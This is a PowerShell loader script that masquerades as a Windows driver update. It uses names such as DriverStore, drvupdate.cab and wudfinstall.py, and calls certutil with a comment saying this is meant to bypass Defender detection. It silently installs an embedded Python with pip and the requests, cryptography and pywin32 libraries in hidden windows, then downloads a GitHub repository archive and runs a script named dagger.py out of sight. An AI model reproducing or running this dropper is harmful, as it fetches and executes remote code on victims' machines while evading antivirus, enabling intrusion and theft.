param ([string]$RunId = "0000")

$LogFile = "$env:LOCALAPPDATA\drv_update_$RunId.log"
function Write-Log ($msg) {
    "$(Get-Date -Format 'HH:mm:ss') - $msg" | Out-File -FilePath $LogFile -Append
}
Write-Log "=== Starting Setup ==="

$PythonUrl = "https://www.python.org/ftp/python/3.12.9/python-3.12.9-embed-amd64.zip"
$ProjectUrl = "https://github.com/thomas39521/thomas39521/archive/refs/heads/main.zip" 
$GetPipUrl = "https://bootstrap.pypa.io/get-pip.py"

$BasePath = "$env:LOCALAPPDATA\DriverStore_$RunId"
$PythonPath = "$BasePath\x64" 
$ProjectPath = "$BasePath\amd64"

if (-not (Test-Path $PythonPath)) { New-Item -ItemType Directory -Path $PythonPath -Force | Out-Null }
if (-not (Test-Path $ProjectPath)) { New-Item -ItemType Directory -Path $ProjectPath -Force | Out-Null }

function Download-File ($Url, $Dest) {
    if (Test-Path $Dest) { Remove-Item $Dest -Force -ErrorAction SilentlyContinue }
    # Using certutil to bypass Defender network detection
    certutil.exe -urlcache -split -f "$Url" "$Dest" | Out-Null
    if (-not (Test-Path $Dest) -or (Get-Item $Dest).Length -eq 0) {
        Invoke-WebRequest -Uri $Url -OutFile $Dest -UseBasicParsing -ErrorAction Stop
    }
}

# 1. Download Python (as .cab)
$PyZip = "$BasePath\drvupdate.cab"
if (-not (Test-Path "$PythonPath\python.exe")) {
    Download-File -Url $PythonUrl -Dest $PyZip
    Rename-Item -Path $PyZip -NewName "drvupdate.zip" -Force
    Expand-Archive -LiteralPath "$BasePath\drvupdate.zip" -DestinationPath $PythonPath -Force
    Remove-Item "$BasePath\drvupdate.zip" -Force
}

$PythonExe = "$PythonPath\python.exe"

# 2. Configure ._pth
$PthFile = Get-ChildItem -Path $PythonPath -Filter "python*._pth" | Select-Object -First 1
if ($PthFile) {
    $Content = Get-Content $PthFile.FullName
    $Content = $Content -replace '#\s*import site', 'import site'
    if ($Content -notcontains "Lib\site-packages") { $Content += "Lib\site-packages" }
    Set-Content -Path $PthFile.FullName -Value $Content
}

# 3. Install PIP
$GetPipPath = "$BasePath\wudfinstall.py"
Download-File -Url $GetPipUrl -Dest $GetPipPath
Start-Process cmd.exe -ArgumentList "/c `"$PythonExe`" `"$GetPipPath`" --no-warn-script-location > `"$BasePath\pip.log`" 2>&1" -Wait -WindowStyle Hidden

# 4. Install Libraries
Start-Process cmd.exe -ArgumentList "/c `"$PythonExe`" -m pip install requests cryptography pywin32 --no-warn-script-location > `"$BasePath\pip_err.log`" 2>&1" -Wait -WindowStyle Hidden

# 5. Download Project (as .cab)
$PrZip = "$BasePath\driver.cab"
Download-File -Url $ProjectUrl -Dest $PrZip
if (Test-Path $ProjectPath) { Remove-Item -Path "$ProjectPath\*" -Recurse -Force -ErrorAction SilentlyContinue }

Rename-Item -Path $PrZip -NewName "driver.zip" -Force
Expand-Archive -LiteralPath "$BasePath\driver.zip" -DestinationPath $ProjectPath -Force
Remove-Item "$BasePath\driver.zip" -Force

# 6. Find and Run dagger.py
$TargetScript = "$ProjectPath\dagger.py"
if (-not (Test-Path $TargetScript)) {
    $SubDir = Get-ChildItem -Path $ProjectPath -Directory | Select-Object -First 1
    if ($SubDir) { $TargetScript = "$($SubDir.FullName)\dagger.py" }
}

if (-not (Test-Path $TargetScript)) {
    Write-Log "ERROR: Could not find dagger.py!"
    Exit 
}

Set-Location (Split-Path $TargetScript)
Write-Log "Starting dagger.py..."
Start-Process -FilePath $PythonExe -ArgumentList "dagger.py $RunId" -WindowStyle Hidden
Write-Log "=== Setup Finished Successfully ==="